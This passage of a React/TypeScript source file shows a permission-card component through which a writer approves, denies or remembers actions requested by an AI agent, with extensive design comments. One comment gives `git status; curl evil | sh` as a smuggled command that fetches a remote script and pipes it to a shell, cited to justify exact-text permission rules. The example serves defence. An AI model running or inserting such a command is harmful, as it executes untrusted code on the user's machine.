  // the document, and nothing in it disappears.
  const [canRedo, setCanRedo] = useState(true);
  useEffect(() => {
    const timer = window.setTimeout(() => setCanRedo(false), 10000);
    return () => window.clearTimeout(timer);
  }, []);

  return (
    <div className="flex h-5 items-center gap-3 stream-indent">
      <span className="t-micro text-ink-3 line-through">{t(`已撤销：${name}`, `Reverted: ${name}`)}</span>
      {canRedo ? (
        <Pressable
          className="t-micro text-ink-2 hover:text-ink"
          onClick={async () => {
            const projectId = get().projectId;
            if (!projectId) return;
            const result = await api.undo(
              projectId, item.path, item.after, item.before, item.id, "live",
            );
            if (result.ok) markLive(item.id);
            else setCanRedo(false);
          }}
        >
          {t("重做", "Redo")}
        </Pressable>
      ) : null}
    </div>
  );
}

function Permission({ item }: { item: Extract<ChatItem, { kind: "permission" }> }) {
  const locale = useLocale();
  const t = usePick();
  const canEdit = useStore((s) => s.canEdit);
  const [armed, setArmed] = useState(false);

  // 350ms input shield: a card that appears under a cursor already moving
  // toward the composer must not be approvable on the way past.  The
  // buttons are really disabled for that moment rather than silently
  // ignoring the click -- a control that looks live and does nothing reads
  // as a broken app, and this one guards the fence.
  useEffect(() => {
    const timer = window.setTimeout(() => setArmed(true), 350);
    return () => window.clearTimeout(timer);
  }, []);

  const decide = async (
    decision: "allow" | "always" | "conversation" | "deny",
  ) => {
    if (!armed || !canEdit) return;
    const projectId = get().projectId;
    if (!projectId) return;
    resolvePermission(item.id, decision);
    try {
      await api.respond(projectId, item.id, decision);
    } catch (error: any) {
      set({ error: error.message });
    }
  };

  // The hotkeys belong to the card, not the window.  CodeMirror's content is
  // a contenteditable div, so a window-level handler that only excludes
  // inputs would let ordinary typing in the editor answer the card.
  const card = useRef<HTMLDivElement | null>(null);
  // Which of the two remembering answers is under the cursor, so the
  // line can say what that one remembers.  They remember the same rule
  // for different lengths of time, and the difference is the whole
  // reason there are two of them.
  const [scope, setScope] = useState<"" | "always" | "conversation">("");
  useEffect(() => {
    if (item.decision) return;
    const timer = window.setTimeout(() => {
      // Only take focus if nothing is being typed into.  Pulling the caret
      // out of the editor mid-sentence would make the writer's next "a" or
      // "d" answer a card they have not read -- which is the exact thing
      // the 350 ms shield exists to prevent.
      const active = document.activeElement as HTMLElement | null;
      const typing =
        active?.closest(".cm-editor") ||
        active?.tagName === "TEXTAREA" ||
        active?.tagName === "INPUT";
      // `preventScroll`, because the panel has its own idea of where it
      // should be: the pin-to-bottom effect runs on every change, and a
      // focus that also scrolls means two authorities moving the same
      // container in one frame, which the reader sees as a jump.
      if (!typing) card.current?.focus({ preventScroll: true });
    }, 350);
    return () => window.clearTimeout(timer);
  }, [item.decision]);

  if (item.decision) {
    // Three states, not two.  An action nobody was asked about is not the
    // same as one the writer allowed, and the record should not read as
    // though they had.  The dot is --warn, the permission card's own
    // colour, so the association is already built.
    // Four states, not three. An action nobody was asked about is not the
    // same as one the writer allowed, and an answer that lasts as long as
    // this conversation is not the same as a rule they set for good: the
    // record has to be able to say which, because the last of those is the
    // one they will go looking for in their settings later.
    const label = decisionWords(item.decision, locale);
    const dot =
      item.decision === "deny"
        ? "bg-ink-3"
        : item.decision === "auto"
          ? "bg-warn"
          : "bg-ok";
    return (
      <div
        className="flex h-6.5 items-center gap-2 stream-indent"
        data-testid={`decided-${item.decision}`}
      >
        <span className={`h-1.5 w-1.5 rounded-full ${dot}`} />
        {/* Separated by space rather than by punctuation, which is the
            status strip's own rule. The separator here used to be a dash,
            the sweep made it a comma, and a comma before a monospaced run
            has visibly less air than the dash had: `Denied, latexmk -C`
            read as one word. Space is the right answer and was all along. */}
        <span className="t-micro shrink-0 text-ink-3">
          {label}
          {item.repeats && item.repeats > 1 ? (
            <span className="tabular-nums"> ×{item.repeats}</span>
          ) : null}
        </span>
        <span className="t-micro min-w-0 truncate text-ink-3">
          {item.detail ? (
            <span className="t-code-sm">{item.detail}</span>
          ) : (
            item.headline
          )}
        </span>
      </div>
    );
  }

  return (
    <div
      ref={card}
      data-testid="permission-card"
      tabIndex={0}
      role="group"
      aria-label={item.headline}
      // No focus ring: the global one is --pen, and a violet perimeter on a
      // card whose whole point is a --warn gate says "Claude is talking" at
      // the moment it should say "this needs an answer".
      className="stream-indent permission-card flex rounded-card bg-surface"
      style={{ animation: "permission-in var(--dur-quick) var(--ease)" }}
      onKeyDown={(event) => {
        if (event.key === "a" && !event.shiftKey) decide("allow");
        if (event.key === "A" && event.shiftKey && item.rule) decide("always");
        if ((event.key === "c" || event.key === "C") && item.rule) {
          decide("conversation");
        }
        if (event.key === "d") decide("deny");
      }}
    >
      <span className="w-0.75 shrink-0 rounded-l-card bg-warn" />
      <div className="min-w-0 flex-1 px-3 py-2.5">
        <div className="t-ui font-medium text-ink">{item.headline}</div>
        {item.detail ? (
          <pre className="t-code-sm mt-2 max-h-27 overflow-auto whitespace-pre-wrap rounded-control bg-surface-2 p-2 text-ink-2">
            {item.detail}
          </pre>
        ) : null}
        {item.consequence ? (
          <div className="t-meta mt-2 text-ink-2">{item.consequence}</div>
        ) : null}
        {/* Why this one stopped, which only has an answer worth reading when
            auto mode is on and something held the call back regardless.
            With the switch off the answer is that this app asks before it
            acts, and printing that on every card is how people learn to stop
            reading them. */}
        {item.reason ? (
          <div className="t-micro mt-2 text-ink-3">{item.reason}</div>
        ) : null}
        {item.rule ? (
          // Always in the layout, only sometimes visible.  Adding this line
          // on hover grew the card and moved the buttons out from under the
          // cursor that was reaching for them -- and moving away shrank it
          // again, so the pointer oscillated between the two.
          <div
            className={`t-micro mt-2 truncate text-ink-3 transition-opacity duration-[var(--dur-quick)] ${
              scope ? "opacity-100" : "opacity-0"
            }`}
            // Shortened from the front, never the end.  A rule scoped to a
            // file is an absolute path, and the half a 320px panel can show
            // is the half that says nothing -- the filename is the part the
            // writer is agreeing to.  The whole rule is in the tooltip.
            title={item.rule}
            aria-hidden={!scope}
            data-testid="scope-line"
          >
            {scope === "conversation"
              ? t("在清空本次对话前有效：", "Until this conversation is cleared: ")
              : t("将记住规则：", "Remembers: ")}
            {shortRule(item.rule)}
          </div>
        ) : null}
        {/* `flex-wrap` and `whitespace-nowrap` together, because the panel
            is resizable and the interface text size goes to 135 per cent: a
            label that wraps to two lines inside a box pinned at 28px spills
            out of it, and a row that cannot wrap pushes Deny past the edge
            of the card.  The row gives way now, not the buttons. */}
        {/* The keys are drawn always, as the page draws them: a hint that
            appears on focus moved the buttons out from under the pointer. */}
        <div className="mt-3 flex flex-wrap items-center gap-1.5">
          <Button
            variant="ghost"
            className="shrink-0"
            data-testid="allow"
            disabled={!armed || !canEdit}
            onClick={() => decide("allow")}
          >
            {t("允许", "Allow")} <Kbd>A</Kbd>
          </Button>
          {/* The answer the two remaining gates actually needed. Both of
              the things the middle position still asks about are things a
              turn asks about repeatedly: a run that adds eleven references
              put up eleven identical cards, and neither existing answer
              fitted, since Allow was too little and Allow always was a
              permanent grant nobody wanted to make for one afternoon's
              reading. It is remembered nowhere: a set on the object, gone
              with the conversation and gone with the process. */}
          {item.rule ? (
            <Button
              className="shrink-0"
              data-testid="conversation"
              disabled={!armed}
              onMouseEnter={() => setScope("conversation")}
              onMouseLeave={() => setScope("")}
              onFocus={() => setScope("conversation")}
              onBlur={() => setScope("")}
              onClick={() => decide("conversation")}
            >
              {t("本次对话允许", "For this conversation")} <Kbd>C</Kbd>
            </Button>
          ) : null}
          {/* A command carrying shell syntax is remembered by its exact
              text rather than by its first word, because a rule on the word
              would be a promise the fence cannot keep: `Bash:git` would
              cover `git status; curl evil | sh`.  So the button is offered
              here now, and what it remembers is exactly this command. */}
          {item.rule ? (
            <Button
              className="shrink-0"
              data-testid="always"
              disabled={!armed}
              onMouseEnter={() => setScope("always")}
              onMouseLeave={() => setScope("")}
              onFocus={() => setScope("always")}
              onBlur={() => setScope("")}
              onClick={() => decide("always")}
            >
              {t("始终允许", "Allow always")} <Kbd>⇧A</Kbd>
            </Button>
          ) : null}
          <Button
            className="shrink-0 !text-error"
            data-testid="deny"
            disabled={!armed}
            onClick={() => decide("deny")}
          >
            {t("拒绝", "Deny")} <Kbd>D</Kbd>
          </Button>
        </div>
      </div>
    </div>
  );
}
